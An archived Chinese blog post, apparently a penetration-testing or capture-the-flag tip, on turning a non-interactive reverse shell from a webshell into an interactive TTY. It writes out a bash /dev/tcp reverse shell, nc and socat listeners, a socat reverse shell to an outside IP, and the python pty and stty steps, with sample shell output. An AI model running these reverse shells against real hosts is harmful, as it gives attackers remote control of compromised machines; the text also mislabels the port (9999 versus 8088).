---
title: 简单shell升级交互式
author: Wells
blog_name: Wells's Blog
blog_url: https://wells.host/
source_url: https://wells.host/posts/a75a4ee7
published_at: '2025-03-27'
archived_at: '2027-01-01'
category: 80-dev-ops
tags: []
summary: 由于脚本语言默认执行系统命令时，是没有获取 tty 的 当Webshell反弹到服务器上时经常都是非交互式的，具体表现为控制符变成了转义序列。在某些时候就很难下一步操作了，比如需要使用vim时显示一堆的控制符，在Ctrl+C时却退出了Shell
  升级Shell为交换式的小Tip：python pty 方式 前提条件是目...
license: 版权归原作者所有
content_hash: sha256:92549838b78510dffda4f3667dd521c27f4369c785a35192ddad7b15692f266f
---

> **原文标题**：简单shell升级交互式
> **作者 / 博客**：Wells（[Wells's Blog](https://wells.host/)）
> **原文链接**：<https://wells.host/posts/a75a4ee7>
> **发布日期**：2025-03-27 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

由于脚本语言默认执行系统命令时，是没有获取 tty 的

当`Webshell`反弹到服务器上时经常都是非交互式的，具体表现为控制符变成了转义序列。在某些时候就很难下一步操作了，比如需要使用`vim`时显示一堆的控制符，在`Ctrl+C`时却退出了Shell

# 升级Shell为交换式的小Tip：

## python pty 方式

> 前提条件是目标主机上需要有python

1. 查看监听服务器终端和`STTY`信息

```
root@localhost:~# echo $TERM
xterm

root@localhost:~# stty -a
speed 38400 baud; rows 47; columns 160; line = 0;
intr = ^C; quit = ^\; erase = ^?; kill = ^U; eof = ^D; eol = <undef>; eol2 = <undef>; swtch = <undef>; start = ^Q; stop = ^S; susp = ^Z; rprnt = ^R; werase = ^W;
lnext = ^V; discard = ^O; min = 1; time = 0;
-parenb -parodd -cmspar cs8 -hupcl -cstopb cread -clocal -crtscts
-ignbrk -brkint -ignpar -parmrk -inpck -istrip -inlcr -igncr icrnl ixon -ixoff -iuclc -ixany -imaxbel -iutf8
opost -olcuc -ocrnl onlcr -onocr -onlret -ofill -ofdel nl0 cr0 tab0 bs0 vt0 ff0
isig icanon iexten echo echoe echok -echonl -noflsh -xcase -tostop -echoprt echoctl echoke -flusho -extproc
```

这里我们的终端信息为`xterm`，stty的行数(rows)为47，列数(columns)为160

2. 在监听服务器开启监听

```
root@localhost:~# nc -lvp 8077
Listening on 0.0.0.0 8077
```

3. 在目标机器执行反弹shell命令

```
bash -i >& /dev/tcp/192.168.1.1/8077 0>&1
```

这里我们反弹的shell为bash，此时监听服务器收到了反弹的shell

```
root@ctf:~# nc -lvp 8077
Listening on 0.0.0.0 8077
Connection received on 1.14.71.254 36490
bash: cannot set terminal process group (432): Inappropriate ioctl for device
bash: no job control in this shell
www-data@09010c0e86d04512:/var/www/html$
```

4. 启用python交互式

```
www-data@09010c0e86d04512:/var/www/html$ python3 -c 'import pty; pty.spawn("/bin/bash")'
<ml$ python3 -c 'import pty; pty.spawn("/bin/bash")'
```

5. 按下`Ctrl+Z`，后台挂起
6. 刷新终端

```
root@ctf:~$ stty raw -echo

root@ctf:~$ fg  #这个指令输入的时候不会回显

www-data@09010c0e86d04512:/var/www/html$ reset
```

可能这时候就会有如下的提示询问终端类型，此时就可以直接输入终端信息然后回车

```
reset: unknown terminal type unknown
Terminal type?
```

若无提示需要设置

```
www-data@6aae652213e24b63:/var/www/html$ export TERM=xterm
```

7. 根据自己的终端信息设置如下参数

```
$ export SHELL=bash
$ stty rows 47 columns 160
```

## socat 反弹Shell

> socat的可执行文件可以从[https://github.com/3ndG4me/socat/releases下载](https://github.com/3ndG4me/socat/releases%E4%B8%8B%E8%BD%BD)

1. 在监听服务器开启监听

```
$ socat file:`tty`,raw,echo=0 tcp-listen:8088
```

这里的`9999`为监听的端口

2. 把socat可执行文件上传到目标机器上，然后执行：

```
user@414e07ee65d84196:~$ ./socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:111.111.111.111:8088
```

其中`111.111.111.111:9999`为监听服务器的IP和端口
